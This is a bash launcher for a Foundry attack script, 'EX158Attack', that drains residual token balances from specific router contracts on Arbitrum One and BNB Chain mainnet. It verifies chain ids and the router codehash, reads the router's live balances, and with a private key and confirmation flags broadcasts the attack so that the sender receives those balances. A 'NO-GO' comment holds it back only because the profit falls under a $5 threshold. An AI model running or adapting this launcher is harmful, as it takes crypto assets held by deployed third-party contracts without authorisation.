#!/usr/bin/env bash
# EX-158 guarded launcher (Arbitrum One 42161 or BNB Chain 56). Default = DRY-RUN (no broadcast).
# NO-GO: gross ~$2.747, net ~$2.075 (<$5 threshold); one-shot residual drain. Do not broadcast.
set -euo pipefail
cd "$(dirname "$0")"

MODE="--dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="--broadcast"; elif [[ "${1:-}" == "--dry-run" || -z "${1:-}" ]]; then MODE="--dry-run"; else echo "Usage: $0 [--dry-run|--broadcast]" >&2; exit 2; fi
CHAIN="${CHAIN:?set CHAIN=arbitrum or bsc}"
case "$CHAIN" in
  arbitrum)
    EXPECT_CID=42161
    ROUTER="0x72A476AB4085228F31562210E9B28D5C21Cb4d2E"
    EXPECT_HASH="0xf0af64c77175b1e61a3ba679b0bb01ef3bb4590f40a984a93e5ed21821eb815c"
    TOKENS=(0xaf88d065e77c8cC2239327C5EDb3A432268e5831 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f 0x912CE59144191C1204E64559FE8253a0e49E6548 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1)
    ;;
  bsc)
    EXPECT_CID=56
    ROUTER="0x0d098EA275531eB2C4d82773A48C31524e035E3B"
    EXPECT_HASH="0x34060e7a036ad020ad09e29cb3d25942508f796bc6c9a6267553964e263df925"
    TOKENS=(0x55d398326f99059fF775485246999027B3197955 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d 0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c 0x2170Ed0880ac9A755fd29B2688956BD959F933F8 0x7130d2A12B9BCbFAe4f2634d864A1Ee1CE3Ead9c)
    ;;
  *) echo "ABORT: CHAIN must be arbitrum or bsc" >&2; exit 2 ;;
esac
RPC_URL="${RPC_URL:?set RPC_URL matching CHAIN}"
cid="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$cid" == "$EXPECT_CID" ]] || { echo "ABORT: chain id=$cid expected $EXPECT_CID" >&2; exit 1; }
latest="$(cast block-number --rpc-url "$RPC_URL")"
codehash="$(cast keccak "$(cast code "$ROUTER" --rpc-url "$RPC_URL")")"
[[ "$codehash" == "$EXPECT_HASH" ]] || { echo "ABORT: router codehash mismatch: $codehash" >&2; exit 1; }
SWAP="$(cast call "$ROUTER" 'swapTarget()(address)' --rpc-url "$RPC_URL" | awk '{print $1}')"
[[ "${SWAP,,}" == "0x0000000000001ff3684f28c67538d4d072c22734" ]] || { echo "ABORT: swapTarget=$SWAP expected AllowanceHolder" >&2; exit 1; }

echo "EX-158 preflight"
echo "  chain=$CHAIN chain_id=$cid latest_block=$latest router=$ROUTER codehash=$codehash swapTarget=$SWAP"
NONZERO=0
for t in "${TOKENS[@]}"; do
  bal="$(cast call "$t" 'balanceOf(address)(uint256)' "$ROUTER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "  token=$t router_balance_raw=$bal"
  [[ "$bal" =~ ^[0-9]+$ ]] && (( bal > 0 )) && NONZERO=$((NONZERO+1)) || true
done
(( NONZERO > 0 )) || { echo "ABORT: router residual balances already drained (all zero)" >&2; exit 1; }
echo "  NO-GO: live gross ~\$2.75 (Arb \$0.248 + BSC \$2.499); all-in net ~\$2.075 (<\$5); one-shot."
echo "  Sender must hold >=1 wei of each component token for issue(1 wei SetToken); script approves helper and attacks."

if [[ "$MODE" == "--dry-run" ]]; then
  DRY_RUN=1 forge script script/EX158Attack.s.sol:EX158Attack --rpc-url "$RPC_URL" -vvvv
  echo "DRY-RUN complete. No transaction broadcast."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY env var for broadcast}"
[[ "${CONFIRM_BROADCAST:-}" == "YES_I_UNDERSTAND_EX158_NO_GO" ]] || { echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX158_NO_GO" >&2; exit 1; }
[[ "${ACKNOWLEDGE_NO_GO:-}" == "YES_I_UNDERSTAND_SUB5_USD_EX158_NO_GO" ]] || { echo "ABORT: set ACKNOWLEDGE_NO_GO=YES_I_UNDERSTAND_SUB5_USD_EX158_NO_GO" >&2; exit 1; }
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
GAS_BAL="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
echo "  sender=$SENDER native_gas_balance_wei=$GAS_BAL"
(( GAS_BAL > 0 )) || { echo "ABORT: sender has zero native gas balance" >&2; exit 1; }
for t in "${TOKENS[@]}"; do
  b="$(cast call "$t" 'balanceOf(address)(uint256)' "$SENDER" --rpc-url "$RPC_URL" | awk '{print $1}')"
  echo "  sender_component_balance token=$t raw=$b"
  [[ "$b" =~ ^[0-9]+$ ]] && (( b >= 1 )) || { echo "ABORT: sender lacks >=1 wei of component $t" >&2; exit 1; }
done
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"
bcid="$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")"
[[ "$bcid" == "$EXPECT_CID" ]] || { echo "ABORT: BROADCAST_RPC_URL chain id=$bcid != $EXPECT_CID" >&2; exit 1; }
echo "  broadcasting on $CHAIN via $BROADCAST_RPC_URL (public sequencer/mempool; see README private route)"
DRY_RUN=0 forge script script/EX158Attack.s.sol:EX158Attack --rpc-url "$BROADCAST_RPC_URL" --broadcast --slow -vvvv
echo "BROADCAST complete; verify router residual balances became <=20 wei and sender received full pre-existing balances."
